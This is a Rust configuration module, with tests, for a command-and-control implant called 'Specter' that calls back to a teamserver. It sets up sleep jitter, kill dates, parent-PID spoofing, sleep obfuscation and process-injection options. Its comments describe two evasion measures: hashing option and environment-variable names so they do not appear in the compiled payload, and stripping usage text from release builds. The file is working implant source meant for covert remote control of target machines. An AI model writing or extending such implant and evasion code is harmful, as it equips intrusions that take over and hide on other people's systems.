//! Agent configuration for the Specter implant.

use std::ffi::{OsStr, OsString};

use crate::error::SpecterError;
use crate::strhash::fnv1a64 as hash_name;

/// Configuration for the Specter agent.
#[derive(Debug, Clone)]
pub struct SpecterConfig {
    /// Teamserver callback URL (e.g. `https://10.0.0.1:443/callback`).
    pub callback_url: String,
    /// PEM-encoded certificate to pin for TLS connections to the teamserver.
    ///
    /// When set, only the teamserver presenting this certificate (or one signed by it) is
    /// trusted. When `None`, the system CA store is used instead.  Baked in at compile time
    /// via the `SPECTER_PINNED_CERT_PEM` environment variable.
    pub pinned_cert_pem: Option<String>,
    /// User-Agent string sent in HTTP callbacks.
    pub user_agent: String,
    /// Sleep delay between callbacks in milliseconds.
    pub sleep_delay_ms: u32,
    /// Jitter percentage (0–100) applied to the sleep delay.
    pub sleep_jitter: u32,
    /// Optional kill date as a Unix timestamp.  The agent exits after this time.
    pub kill_date: Option<i64>,
    /// Optional working-hours bitmask.
    pub working_hours: Option<i32>,
    /// Spoofed parent PID for child process creation (set by `CommandProcPpidSpoof`).
    pub ppid_spoof: Option<u32>,
    /// Verbose output flag (set by `CommandConfig` / `ImplantVerbose`).
    pub verbose: bool,
    /// Sleep obfuscation technique identifier.
    pub sleep_technique: u32,
    /// Whether COFF execution uses a dedicated thread.
    pub coffee_threaded: bool,
    /// Whether COFF execution uses a Vectored Exception Handler.
    pub coffee_veh: bool,
    /// Default memory allocation technique identifier.
    pub memory_alloc: u32,
    /// U4 screen-capture pilot switch: `0` = native pipeline (default),
    /// `1` = prefer `screen-capture` plugin for inline capture/encode.
    /// Backed by DemonConfigKey::MemoryExecute for wire compatibility.
    pub memory_execute: u32,
    /// Default process injection backend identifier.
    /// `0` = classic BOF chain (default); `1` = experimental upstream
    /// `poolparty-oxide` for the Shellcode `Inject` way only (other ways and
    /// failures fall back to classic BOF).
    pub inject_technique: u32,
    /// Sleep-obfuscation spoof thread start address: `(library, function, offset)`.
    pub spf_thread_addr: Option<(String, String, u32)>,
    /// Injection spoof address: `(library, function, offset)`.
    pub inject_spoof_addr: Option<(String, String, u32)>,
    /// Default 64-bit spawn process path for injection.
    pub spawn64: Option<String>,
    /// Default 32-bit spawn process path for injection.
    pub spawn32: Option<String>,
    /// Base64-encoded X25519 listener public key for ECDH new-protocol transport.
    ///
    /// When set, the agent performs an ECDH handshake on first check-in and sends
    /// all subsequent traffic as AES-256-GCM encrypted session packets with no
    /// plaintext magic, size, or agent ID on the wire.
    /// When `None`, the agent uses the legacy Demon binary protocol.
    pub listener_pub_key: Option<String>,
    /// 屏幕 UDP 中转端主机名覆盖值。
    ///
    /// 优先级低于 2590 启动载荷自带的主机名，高于回调 URL 的主机名。
    /// `None` 表示按回调 URL 推断；由 teamserver 以 `SPECTER_SCREEN_UDP_HOST`
    /// 烘焙，也可用 `--screen-udp-host` / `SPECTER_SCREEN_UDP_HOST` 覆盖。
    pub screen_udp_host: Option<String>,
    /// 屏幕 UDP 中转端端口覆盖值。
    ///
    /// `0` 表示「未指定」，此时同样先看 2590 载荷、再看缺省 2601。
    /// 由 teamserver 以 `SPECTER_SCREEN_UDP_PORT` 烘焙，也可用
    /// `--screen-udp-port` / `SPECTER_SCREEN_UDP_PORT` 覆盖。
    pub screen_udp_port: u16,
}

impl SpecterConfig {
    /// Build a configuration from command-line arguments and environment variables.
    ///
    /// Environment variables are applied first and may be overridden by CLI flags:
    /// `SPECTER_CALLBACK_URL`, `SPECTER_LISTENER_PUB_KEY`, `SPECTER_USER_AGENT`,
    /// `SPECTER_SLEEP_DELAY_MS`, `SPECTER_SLEEP_JITTER`, `SPECTER_KILL_DATE`,
    /// and `SPECTER_WORKING_HOURS`.
    pub fn from_sources<I, S, J, K, V>(args: I, env: J) -> Result<Self, SpecterError>
    where
        I: IntoIterator<Item = S>,
        S: Into<OsString>,
        J: IntoIterator<Item = (K, V)>,
        K: Into<OsString>,
        V: Into<OsString>,
    {
        let mut config = Self::default();
        config.apply_env(env)?;
        config.apply_args(args)?;
        config.validate()?;
        Ok(config)
    }

    /// Validate the configuration, returning an error if any field is invalid.
    pub fn validate(&self) -> Result<(), SpecterError> {
        if self.callback_url.is_empty() {
            return Err(SpecterError::InvalidConfig("callback_url must not be empty"));
        }
        if self.user_agent.is_empty() {
            return Err(SpecterError::InvalidConfig("user_agent must not be empty"));
        }
        if self.sleep_jitter > 100 {
            return Err(SpecterError::InvalidConfig("sleep_jitter must be 0–100"));
        }
        Ok(())
    }

    /// Return CLI help text for the Specter binary.
    ///
    /// debug 构建保留完整参数与环境变量清单（排障/单测用）；release 载荷不
    /// 输出清单，避免把功能开关与变量名写进产物。
    #[cfg(debug_assertions)]
    pub fn usage() -> &'static str {
        concat!(
            "Usage: specter [options]\n\n",
            "Options:\n",
            "  --callback-url URL       Teamserver callback endpoint\n",
            "  --listener-pub-key KEY   Base64 X25519 listener public key for ECDH transport\n",
            "  --user-agent VALUE       HTTP User-Agent header\n",
            "  --sleep-delay-ms N       Base sleep interval in milliseconds\n",
            "  --sleep-jitter N         Sleep jitter percentage (0-100)\n",
            "  --kill-date UNIX_TS      Exit after this Unix timestamp\n",
            "  --working-hours MASK     Working-hours bitmask advertised in init\n",
            "  --screen-udp-host HOST   Screen UDP relay host (default: callback host)\n",
            "  --screen-udp-port N      Screen UDP relay port (0 = unset, default 2601)\n",
            "  -h, --help               Show this help text\n\n",
            "Environment:\n",
            "  SPECTER_CALLBACK_URL, SPECTER_LISTENER_PUB_KEY, SPECTER_USER_AGENT,\n",
            "  SPECTER_SLEEP_DELAY_MS, SPECTER_SLEEP_JITTER, SPECTER_KILL_DATE,\n",
            "  SPECTER_WORKING_HOURS, SPECTER_PINNED_CERT_PEM,\n",
            "  SPECTER_SCREEN_UDP_HOST, SPECTER_SCREEN_UDP_PORT\n",
        )
    }

    /// Release 构建不携带参数与环境变量清单。
    #[cfg(not(debug_assertions))]
    pub fn usage() -> &'static str {
        "Usage: <binary> [options]\n"
    }

    fn apply_env<J, K, V>(&mut self, env: J) -> Result<(), SpecterError>
    where
        J: IntoIterator<Item = (K, V)>,
        K: Into<OsString>,
        V: Into<OsString>,
    {
        // 环境变量名按 FNV-1a 哈希匹配：名字字面量只出现在 const 初始化器里，
        // 错误文案使用运行时读到的变量名，不额外嵌入敏感字符串。
        const H_CALLBACK_URL: u64 = hash_name(b"SPECTER_CALLBACK_URL");
        const H_USER_AGENT: u64 = hash_name(b"SPECTER_USER_AGENT");
        const H_SLEEP_DELAY_MS: u64 = hash_name(b"SPECTER_SLEEP_DELAY_MS");
        const H_SLEEP_JITTER: u64 = hash_name(b"SPECTER_SLEEP_JITTER");
        const H_KILL_DATE: u64 = hash_name(b"SPECTER_KILL_DATE");
        const H_WORKING_HOURS: u64 = hash_name(b"SPECTER_WORKING_HOURS");
        const H_PINNED_CERT_PEM: u64 = hash_name(b"SPECTER_PINNED_CERT_PEM");
        const H_LISTENER_PUB_KEY: u64 = hash_name(b"SPECTER_LISTENER_PUB_KEY");
        const H_SCREEN_UDP_HOST: u64 = hash_name(b"SPECTER_SCREEN_UDP_HOST");
        const H_SCREEN_UDP_PORT: u64 = hash_name(b"SPECTER_SCREEN_UDP_PORT");

        for (key, value) in env {
            let key = key.into();
            let value = value.into();
            let Some(key_str) = key.to_str() else {
                continue;
            };
            match hash_name(key_str.as_bytes()) {
                H_CALLBACK_URL => {
                    self.callback_url = parse_os_string(value, key_str)?;
                }
                H_USER_AGENT => {
                    self.user_agent = parse_os_string(value, key_str)?;
                }
                H_SLEEP_DELAY_MS => {
                    self.sleep_delay_ms = parse_os_value(&value, key_str)?;
                }
                H_SLEEP_JITTER => {
                    self.sleep_jitter = parse_os_value(&value, key_str)?;
                }
                H_KILL_DATE => {
                    self.kill_date = Some(parse_os_value(&value, key_str)?);
                }
                H_WORKING_HOURS => {
                    self.working_hours = Some(parse_os_value(&value, key_str)?);
                }
                H_PINNED_CERT_PEM => {
                    self.pinned_cert_pem = Some(parse_os_string(value, key_str)?);
                }
                H_LISTENER_PUB_KEY => {
                    self.listener_pub_key = Some(parse_os_string(value, key_str)?);
                }
                H_SCREEN_UDP_HOST => {
                    self.screen_udp_host = Some(parse_os_string(value, key_str)?);
                }
                H_SCREEN_UDP_PORT => {
                    let port: u16 = parse_os_value(&value, key_str)?;
                    self.screen_udp_port = port;
                }
                _ => {}
            }
        }

        Ok(())
    }

    fn apply_args<I, S>(&mut self, args: I) -> Result<(), SpecterError>
    where
        I: IntoIterator<Item = S>,
        S: Into<OsString>,
    {
        let mut args = args.into_iter().map(Into::into);
        let _program_name = args.next();

        while let Some(argument) = args.next() {
            let argument_string = parse_os_string(argument, "argument")?;
            if matches!(argument_string.as_str(), "-h" | "--help") {
                continue;
            }

            let (flag, inline_value) = match argument_string.split_once('=') {
                Some((flag, value)) => (flag, Some(value.to_string())),
                None => (argument_string.as_str(), None),
            };

            let value = match inline_value {
                Some(value) => value,
                None => {
                    let next = args.next().ok_or_else(|| {
                        SpecterError::Argument(format!("missing value for {flag}"))
                    })?;
                    parse_os_string(next, flag)?
                }
            };

            // 参数名同样按哈希匹配（字面量只在 const 里，不进入产物）。
            const H_FLAG_CALLBACK_URL: u64 = hash_name(b"--callback-url");
            const H_FLAG_USER_AGENT: u64 = hash_name(b"--user-agent");
            const H_FLAG_SLEEP_DELAY_MS: u64 = hash_name(b"--sleep-delay-ms");
            const H_FLAG_SLEEP_JITTER: u64 = hash_name(b"--sleep-jitter");
            const H_FLAG_KILL_DATE: u64 = hash_name(b"--kill-date");
            const H_FLAG_WORKING_HOURS: u64 = hash_name(b"--working-hours");
            const H_FLAG_LISTENER_PUB_KEY: u64 = hash_name(b"--listener-pub-key");
            const H_FLAG_SCREEN_UDP_HOST: u64 = hash_name(b"--screen-udp-host");
            const H_FLAG_SCREEN_UDP_PORT: u64 = hash_name(b"--screen-udp-port");

            match hash_name(flag.as_bytes()) {
                H_FLAG_CALLBACK_URL => self.callback_url = value,
                H_FLAG_USER_AGENT => self.user_agent = value,
                H_FLAG_SLEEP_DELAY_MS => {
                    self.sleep_delay_ms = parse_string_value(&value, flag)?;
                }
                H_FLAG_SLEEP_JITTER => {
                    self.sleep_jitter = parse_string_value(&value, flag)?;
                }
                H_FLAG_KILL_DATE => {
                    self.kill_date = Some(parse_string_value(&value, flag)?);
                }
                H_FLAG_WORKING_HOURS => {
                    self.working_hours = Some(parse_string_value(&value, flag)?);
                }
                H_FLAG_LISTENER_PUB_KEY => {
                    self.listener_pub_key = Some(value);
                }
                H_FLAG_SCREEN_UDP_HOST => {
                    self.screen_udp_host = Some(value);
                }
                H_FLAG_SCREEN_UDP_PORT => {
                    self.screen_udp_port = parse_string_value(&value, flag)?;
                }
                _ => return Err(SpecterError::Argument(format!("unknown argument {flag}"))),
            }
        }

        Ok(())
    }
}

/// 生产构建只接受 master 烘焙/显式配置的回连地址；测试构建提供本地回环值。
fn default_callback_url() -> String {
    if let Some(value) = option_env!("SPECTER_CALLBACK_URL") {
        return value.to_owned();
    }
    #[cfg(test)]
    {
        String::from("https://127.0.0.1:40056/")
    }
    #[cfg(not(test))]
    {
        String::new()
    }
}

/// 生产构建只接受 master 烘焙/显式配置的 UA；测试构建使用中性占位值。
fn default_user_agent() -> String {
    if let Some(value) = option_env!("SPECTER_USER_AGENT") {
        return value.to_owned();
    }
    #[cfg(test)]
    {
        String::from("specter-test-agent")
    }
    #[cfg(not(test))]
    {
        String::new()
    }
}

impl Default for SpecterConfig {
    fn default() -> Self {
        Self {
            callback_url: default_callback_url(),
            // Baked in at compile time — set SPECTER_PINNED_CERT_PEM when building the implant.
            pinned_cert_pem: option_env!("SPECTER_PINNED_CERT_PEM").map(str::to_string),
            user_agent: default_user_agent(),
            sleep_delay_ms: parse_compile_env_u32(H_ENV_SLEEP_DELAY_MS).unwrap_or(5000),
            sleep_jitter: parse_compile_env_u32(H_ENV_SLEEP_JITTER).unwrap_or(20),
            kill_date: parse_compile_env_i64(),
            working_hours: parse_compile_env_i32(),
            ppid_spoof: None,
            verbose: false,
            sleep_technique: crate::sleep_obf::SLEEP_TECHNIQUE_HARDENED,
            coffee_threaded: false,
            coffee_veh: false,
            memory_alloc: 0,
            memory_execute: 0,
            inject_technique: 0,
            spf_thread_addr: None,
            inject_spoof_addr: None,
            spawn64: None,
            spawn32: None,
            listener_pub_key: option_env!("SPECTER_LISTENER_PUB_KEY").map(str::to_string),
            screen_udp_host: option_env!("SPECTER_SCREEN_UDP_HOST").map(str::to_string),
            // 端口超出 u16 范围时当作未指定，避免静默截断到错误端口。
            screen_udp_port: parse_compile_env_u32(H_ENV_SCREEN_UDP_PORT)
                .and_then(|port| u16::try_from(port).ok())
                .unwrap_or(0),
        }
    }
}

/// 编译期烘焙环境变量名的哈希键（名字字面量只出现在 const 初始化器里）。
const H_ENV_SLEEP_DELAY_MS: u64 = hash_name(b"SPECTER_SLEEP_DELAY_MS");
const H_ENV_SLEEP_JITTER: u64 = hash_name(b"SPECTER_SLEEP_JITTER");
const H_ENV_SCREEN_UDP_PORT: u64 = hash_name(b"SPECTER_SCREEN_UDP_PORT");

fn parse_compile_env_u32(key: u64) -> Option<u32> {
    let raw = match key {
        H_ENV_SLEEP_DELAY_MS => option_env!("SPECTER_SLEEP_DELAY_MS"),
        H_ENV_SLEEP_JITTER => option_env!("SPECTER_SLEEP_JITTER"),
        H_ENV_SCREEN_UDP_PORT => option_env!("SPECTER_SCREEN_UDP_PORT"),
        _ => None,
    };
    raw.and_then(|v| if v.is_empty() { None } else { v.parse::<u32>().ok() })
}

fn parse_compile_env_i64() -> Option<i64> {
    option_env!("SPECTER_KILL_DATE")
        .and_then(|v| if v.is_empty() { None } else { v.parse::<i64>().ok() })
}

fn parse_compile_env_i32() -> Option<i32> {
    option_env!("SPECTER_WORKING_HOURS")
        .and_then(|v| if v.is_empty() { None } else { v.parse::<i32>().ok() })
}

fn parse_os_string(value: OsString, key: &str) -> Result<String, SpecterError> {
    value.into_string().map_err(|_| SpecterError::Argument(format!("{key} must be valid UTF-8")))
}

fn parse_os_value<T>(value: &OsStr, key: &str) -> Result<T, SpecterError>
where
    T: std::str::FromStr,
{
    let value = value
        .to_str()
        .ok_or_else(|| SpecterError::Argument(format!("{key} must be valid UTF-8")))?;
    parse_string_value(value, key)
}

fn parse_string_value<T>(value: &str, key: &str) -> Result<T, SpecterError>
where
    T: std::str::FromStr,
{
    value
        .parse::<T>()
        .map_err(|_| SpecterError::Argument(format!("invalid value for {key}: {value}")))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn default_config_is_valid() {
        let config = SpecterConfig::default();
        assert!(config.validate().is_ok());
    }

    #[test]
    fn empty_callback_url_is_invalid() {
        let config = SpecterConfig { callback_url: String::new(), ..Default::default() };
        assert!(config.validate().is_err());
    }

    #[test]
    fn empty_user_agent_is_invalid() {
        let config = SpecterConfig { user_agent: String::new(), ..Default::default() };
        assert!(config.validate().is_err());
    }

    /// Regression for smartlink-g5445: the teamserver bakes callback URL
    /// and related listener fields via `cargo build`-time env vars.  The
    /// `default()` implementation must read them via `option_env!` so the
    /// values end up embedded in the compiled binary, rather than being
    /// looked up via `std::env::var` only at agent runtime (when the target
    /// host's environment does not contain them).
    #[test]
    fn default_honors_compile_time_callback_url_env() {
        let config = SpecterConfig::default();
        let expected = option_env!("SPECTER_CALLBACK_URL").unwrap_or("https://127.0.0.1:40056/");
        assert_eq!(config.callback_url, expected);
    }

    #[test]
    fn default_honors_compile_time_user_agent_env() {
        let config = SpecterConfig::default();
        if let Some(expected) = option_env!("SPECTER_USER_AGENT") {
            assert_eq!(config.user_agent, expected);
        }
    }

    #[test]
    fn default_honors_compile_time_listener_pub_key_env() {
        let config = SpecterConfig::default();
        assert_eq!(config.listener_pub_key.as_deref(), option_env!("SPECTER_LISTENER_PUB_KEY"));
    }

    #[test]
    fn jitter_over_100_is_invalid() {
        let config = SpecterConfig { sleep_jitter: 101, ..Default::default() };
        assert!(config.validate().is_err());
    }

    #[test]
    fn from_sources_applies_environment_values() {
        let config = SpecterConfig::from_sources(
            ["specter"],
            [
                ("SPECTER_CALLBACK_URL", "https://teamserver.local/"),
                ("SPECTER_USER_AGENT", "specter-test"),
                ("SPECTER_SLEEP_DELAY_MS", "1500"),
                ("SPECTER_SLEEP_JITTER", "15"),
                ("SPECTER_KILL_DATE", "1700000000"),
                ("SPECTER_WORKING_HOURS", "255"),
            ],
        )
        .expect("config");

        assert_eq!(config.callback_url, "https://teamserver.local/");
        assert_eq!(config.user_agent, "specter-test");
        assert_eq!(config.sleep_delay_ms, 1500);
        assert_eq!(config.sleep_jitter, 15);
        assert_eq!(config.kill_date, Some(1_700_000_000));
        assert_eq!(config.working_hours, Some(255));
        assert!(config.pinned_cert_pem.is_none());
    }

    #[test]
    fn from_sources_applies_pinned_cert_pem_from_env() {
        let config = SpecterConfig::from_sources(
            ["specter"],
            [
                ("SPECTER_CALLBACK_URL", "https://teamserver.local/"),
                (
                    "SPECTER_PINNED_CERT_PEM",
                    "-----BEGIN CERTIFICATE-----\nMIIB\n-----END CERTIFICATE-----\n",
                ),
            ],
        )
        .expect("config");

        assert_eq!(
            config.pinned_cert_pem.as_deref(),
            Some("-----BEGIN CERTIFICATE-----\nMIIB\n-----END CERTIFICATE-----\n")
        );
    }

    #[test]
    fn from_sources_prefers_cli_over_environment() {
        let config = SpecterConfig::from_sources(
            [
                "specter",
                "--callback-url",
                "https://override.local/",
                "--sleep-delay-ms=2500",
                "--sleep-jitter",
                "5",
            ],
            [("SPECTER_CALLBACK_URL", "https://env.local/"), ("SPECTER_SLEEP_DELAY_MS", "1000")],
        )
        .expect("config");

        assert_eq!(config.callback_url, "https://override.local/");
        assert_eq!(config.sleep_delay_ms, 2500);
        assert_eq!(config.sleep_jitter, 5);
    }

    #[test]
    fn from_sources_rejects_unknown_arguments() {
        let error = SpecterConfig::from_sources(
            ["specter", "--bogus", "value"],
            std::iter::empty::<(&str, &str)>(),
        )
        .expect_err("unknown flag should fail");
        assert!(matches!(
            error,
            SpecterError::Argument(message) if message.contains("--bogus")
        ));
    }

    #[test]
    fn from_sources_rejects_invalid_numeric_values() {
        let error = SpecterConfig::from_sources(
            ["specter", "--sleep-jitter", "oops"],
            std::iter::empty::<(&str, &str)>(),
        )
        .expect_err("invalid number should fail");
        assert!(matches!(
            error,
            SpecterError::Argument(message) if message.contains("--sleep-jitter")
        ));
    }

    #[test]
    fn usage_mentions_supported_inputs() {
        let usage = SpecterConfig::usage();
        assert!(usage.contains("--callback-url"));
        assert!(usage.contains("SPECTER_CALLBACK_URL"));
    }

    #[test]
    fn default_sleep_jitter_is_20_percent() {
        let config = SpecterConfig::default();
        assert_eq!(config.sleep_jitter, 20);
    }

    #[test]
    fn default_user_agent_is_not_a_browser_fingerprint() {
        let config = SpecterConfig::default();
        if option_env!("SPECTER_USER_AGENT").is_none() {
            assert_eq!(config.user_agent, "specter-test-agent");
            assert!(!config.user_agent.contains("Chrome/"));
            assert!(!config.user_agent.contains("Windows NT"));
        }
    }

    #[test]
    fn config_override_takes_precedence_over_defaults() {
        let config = SpecterConfig::from_sources(
            ["specter", "--sleep-jitter", "5", "--user-agent", "custom-ua"],
            std::iter::empty::<(&str, &str)>(),
        )
        .expect("config");
        assert_eq!(config.sleep_jitter, 5);
        assert_eq!(config.user_agent, "custom-ua");
    }

    #[test]
    fn removed_amsi_etw_flag_is_rejected_and_not_advertised() {
        let error = SpecterConfig::from_sources(
            ["specter", "--amsi-etw", "none"],
            std::iter::empty::<(&str, &str)>(),
        )
        .expect_err("removed flag must be rejected");
        assert!(matches!(
            error,
            SpecterError::Argument(ref message) if message.contains("--amsi-etw")
        ));
        #[cfg(debug_assertions)]
        {
            let usage = SpecterConfig::usage();
            assert!(!usage.contains("--amsi-etw"));
            assert!(!usage.contains("SPECTER_AMSI_ETW"));
        }
    }
}
